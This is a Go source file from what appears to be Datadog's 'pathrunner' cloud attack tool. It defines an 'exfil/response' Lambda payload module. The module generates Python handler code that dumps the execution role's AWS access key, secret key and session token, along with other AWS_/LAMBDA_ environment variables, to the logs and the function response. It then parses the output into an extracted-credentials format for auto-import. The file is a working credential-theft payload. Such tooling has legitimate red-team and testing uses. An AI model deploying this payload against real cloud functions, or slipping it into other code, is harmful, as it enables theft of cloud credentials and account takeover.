// Unless explicitly stated otherwise, all files in this repository are licensed under the Apache-2.0 License.
// This product includes software developed at Datadog (https://www.datadoghq.com/)
// Copyright 2026 Datadog, Inc.

package lambda

import (
	"encoding/json"
	"fmt"
	"github.com/DataDog/pathrunner/pkg/modules"
	"github.com/DataDog/pathrunner/pkg/payloads"
	"strings"
)

// ExfilResponsePayload extracts the execution role's session credentials and
// returns them in the Lambda function response.
//
// Lean by construction: the credentials are present in the Lambda runtime's
// environment variables from boot, so this payload performs ZERO SDK imports
// and ZERO API calls — it reads the env, prints the dump to stdout (CloudWatch
// Logs; `aws lambda invoke --log-type Tail` captures it even when the call
// times out) and returns it in the response for synchronous invocations.
// History: an earlier implementation imported boto3 and made an STS
// GetCallerIdentity call it did not need, which raced short function timeouts
// on slow hosts (Cybr lambda-004, 2026-12-08) — the lean shape avoids that
// entire class of failure. Printed session creds remain valid ~1h.
type ExfilResponsePayload struct{}

func NewExfilResponsePayload() *ExfilResponsePayload {
	return &ExfilResponsePayload{}
}

func init() {
	_ = payloads.Register(NewExfilResponsePayload())
}

func (p *ExfilResponsePayload) GetName() string {
	return "exfil/response"
}

func (p *ExfilResponsePayload) GetDescription() string {
	return "Lean env-var credential dump: zero imports/API calls, prints to logs and returns in the function response (timeout-robust)"
}

func (p *ExfilResponsePayload) GetTags() []string {
	return []string{
		payloads.TagServiceLambda,
		payloads.TagLanguagePython,
		payloads.TagTechniqueExfil,
		payloads.TagTransportResponse,
	}
}

func (p *ExfilResponsePayload) GetOptions() []modules.Option {
	return []modules.Option{
		{
			Name:        "INCLUDE_ENV",
			Description: "Include AWS_/LAMBDA_ environment variables in output",
			Required:    false,
			Default:     "true",
		},
	}
}

func (p *ExfilResponsePayload) Validate(options map[string]string) error {
	return nil // no required options
}

func (p *ExfilResponsePayload) GenerateCode(options map[string]string) (string, error) {
	includeEnv := options["INCLUDE_ENV"] != "false" // default true

	envCode := ""
	if includeEnv {
		envCode = `
    result['environment'] = {
        k: v for k, v in os.environ.items()
        if k.startswith('AWS_') or k.startswith('LAMBDA_')
    }`
	}

	code := `import json
import os

def lambda_handler(event, context):
    # Lean credential dump — no SDK imports, no API calls.
    # The execution role's session credentials are in the environment
    # from boot; read them, print them (CloudWatch Logs / invoke
    # --log-type Tail), and return them for sync invocations.
    result = {
        'message': 'Pathrunner credential exfiltration',
        'request_id': getattr(context, 'aws_request_id', None),
        'credentials': {
            'access_key_id': os.environ.get('AWS_ACCESS_KEY_ID'),
            'secret_access_key': os.environ.get('AWS_SECRET_ACCESS_KEY'),
            'session_token': os.environ.get('AWS_SESSION_TOKEN'),
        },
        'region': os.environ.get('AWS_REGION') or os.environ.get('AWS_DEFAULT_REGION'),
        'function_name': getattr(context, 'function_name', None),
        'status': 'success',
    }` + envCode + `

    payload = json.dumps(result, indent=2, default=str)
    print(payload)
    return {
        'statusCode': 200,
        'body': payload
    }
`

	return code, nil
}

// ProcessResult parses the Lambda invoke response and renders the extracted
// credentials in the standard "Extracted Credentials: AWS_ACCESS_KEY_ID=..."
// format that downstream credential auto-import consumes.
func (p *ExfilResponsePayload) ProcessResult(result string) (string, error) {
	var lambdaResponse map[string]interface{}
	if err := json.Unmarshal([]byte(result), &lambdaResponse); err != nil {
		return result, err
	}

	body, ok := lambdaResponse["body"].(string)
	if !ok {
		// Invocation may have timed out — the print() copy still lives in
		// CloudWatch Logs; surface where to find it.
		var out strings.Builder
		out.WriteString("=== Credential Exfiltration Results ===\n\n")
		out.WriteString("No response body captured. The payload prints the credential dump to\n")
		out.WriteString("stdout — retrieve it from the function logs even on timeout:\n")
		out.WriteString("  aws lambda invoke --function-name <FUNCTION_NAME> --log-type Tail \\\n")
		out.WriteString("    --payload '{}' --query 'LogResult' --output text | base64 -d\n")
		return out.String(), nil
	}

	var parsedBody map[string]interface{}
	if err := json.Unmarshal([]byte(body), &parsedBody); err != nil {
		return result, err
	}

	var output strings.Builder
	output.WriteString("=== Credential Exfiltration Results ===\n\n")

	if status, ok := parsedBody["status"].(string); ok && status == "error" {
		if errorMsg, ok := parsedBody["error"].(string); ok {
			output.WriteString("ERROR: " + errorMsg + "\n")
		}
		return output.String(), nil
	}

	if credentials, ok := parsedBody["credentials"].(map[string]interface{}); ok {
		output.WriteString("Extracted Credentials:\n")
		if accessKey, ok := credentials["access_key_id"].(string); ok && accessKey != "" {
			output.WriteString("  AWS_ACCESS_KEY_ID=" + accessKey + "\n")
		}
		if secretKey, ok := credentials["secret_access_key"].(string); ok && secretKey != "" {
			output.WriteString("  AWS_SECRET_ACCESS_KEY=" + secretKey + "\n")
		}
		if sessionToken, ok := credentials["session_token"].(string); ok && sessionToken != "" {
			output.WriteString("  AWS_SESSION_TOKEN=" + sessionToken + "\n")
		}
		output.WriteString("\n")
	} else {
		return output.String(), fmt.Errorf("no credentials found in payload output")
	}

	if region, ok := parsedBody["region"].(string); ok {
		output.WriteString("Region: " + region + "\n\n")
	}

	if env, ok := parsedBody["environment"].(map[string]interface{}); ok {
		output.WriteString("Environment Variables:\n")
		for key, value := range env {
			if strValue, ok := value.(string); ok {
				output.WriteString("  " + key + "=" + strValue + "\n")
			}
		}
		output.WriteString("\n")
	}

	return output.String(), nil
}
